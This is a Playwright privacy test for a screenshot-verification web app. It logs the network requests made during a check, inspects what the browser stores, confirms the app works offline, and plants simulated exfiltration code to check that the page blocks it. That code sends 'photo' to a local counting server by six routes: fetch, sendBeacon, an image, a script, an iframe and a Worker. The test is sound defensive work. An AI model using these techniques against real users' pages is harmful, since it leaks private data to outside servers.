// Privacy test: (1) records every network request made while a screenshot is checked, (2) shows what is
// stored, (3) checks it works offline, (4) plants "bad code" that tries to send data to another server
// (a local one that counts what reaches it) and checks that the browser blocks it.   npm run privacy
import { createServer } from "node:http";
import { spawn } from "node:child_process";
import { chromium } from "playwright-core";
const PORT = 4331, HOME = `http://localhost:${PORT}`;
const server = spawn(process.execPath, ["node_modules/vite/bin/vite.js", "preview", "--port", String(PORT), "--strictPort"]);
await new Promise((ok, fail) => { server.stdout.on("data", d => String(d).includes(String(PORT)) && ok()); server.on("exit", c => fail(new Error("server stopped " + c))); });
let hits = [];
const spy = createServer((q, r) => { hits.push(q.url); r.setHeader("Access-Control-Allow-Origin", "*"); r.end("ok"); });
await new Promise(ok => spy.listen(4399, ok));
const b = await chromium.launch({ executablePath: "C:/Program Files/Google/Chrome/Application/chrome.exe" });
let bad = 0;
try {
  const ctx = await b.newContext(), page = await ctx.newPage(), reqs = [];
  ctx.on("request", r => reqs.push({ m: r.method(), u: r.url(), body: r.postDataBuffer()?.length ?? 0 }));
  await page.goto(HOME); await page.waitForLoadState("networkidle");
  const before = reqs.length;
  await page.setInputFiles('[data-testid="file"]', "samples/out/genuine-payment.png");
  await page.waitForSelector('[data-testid="result"]', { timeout: 120000 });
  await page.waitForTimeout(3000);
  for (const r of reqs.slice(before)) console.log(r.m, r.u.slice(0, 110), "sent bytes:", r.body);
  const outside = reqs.filter(r => !r.u.startsWith(HOME) && !/^(blob|data):/.test(r.u)), sent = reqs.filter(r => r.m !== "GET" || r.body);
  bad = outside.length + sent.length;
  console.log(`requests: ${reqs.length}; to other servers: ${outside.length}; carrying data: ${sent.length}`);
  console.log("stored:", await page.evaluate(async () => ({ localStorage: { ...localStorage }, caches: await caches.keys(), dbs: (await indexedDB.databases()).map(d => d.name) })));
  const tries = async p => { await p.evaluate(async () => {
      const S = "http://localhost:4399/", quiet = f => Promise.resolve().then(f).catch(() => {});
      await quiet(() => fetch(S + "fetch", { method: "POST", body: "photo" }));
      await quiet(() => navigator.sendBeacon(S + "beacon", "photo"));
      new Image().src = S + "image?photo";
      const s = document.createElement("script"); s.src = S + "script"; document.head.append(s);
      const f = document.createElement("iframe"); f.src = S + "frame"; document.body.append(f);
      new Worker(URL.createObjectURL(new Blob([`fetch("${S}worker",{method:"POST",body:"photo"}).catch(()=>{})`])));
    }); await p.waitForTimeout(2000); };
  // Control: the same bad code on a page without the rule must get through, or this test proves nothing
  const free = await (await b.newContext()).newPage(); await free.goto("http://localhost:4399/page"); hits = [];
  await tries(free); const control = hits.filter(h => h !== "/favicon.ico"); hits = [];
  await tries(page);
  console.log(`planted bad code: without the rule ${control.length} of 6 got out (${control.join(" ")}); in ScreenProof ${hits.length} got out ${hits.join(" ")}`);
  if (hits.length || control.length < 6) bad++;
  await ctx.setOffline(true);
  await page.click('button:has-text("Check another")');
  await page.setInputFiles('[data-testid="file"]', "samples/out/fake-weekday.png");
  await page.waitForSelector('[data-verdict="likely_fake"]', { timeout: 60000 });
  console.log("offline check: works");
  // A new visitor: one visit and one check, website closed, internet off, website opened again
  const fresh = await b.newContext(), weekday = async p => {
    await p.setInputFiles('[data-testid="file"]', "samples/out/fake-weekday.png");
    await p.waitForSelector('[data-verdict="likely_fake"]', { timeout: 60000 });
  };
  const first = await fresh.newPage(); await first.goto(HOME); await first.evaluate(() => navigator.serviceWorker.ready.then(() => 0));
  await weekday(first); await first.close();
  await fresh.setOffline(true);
  const again = await fresh.newPage(); await again.goto(HOME); await weekday(again);
  console.log("opened again offline after one visit: works");
} finally { await b.close(); server.kill(); spy.close(); }
process.exit(bad ? 1 : 0);
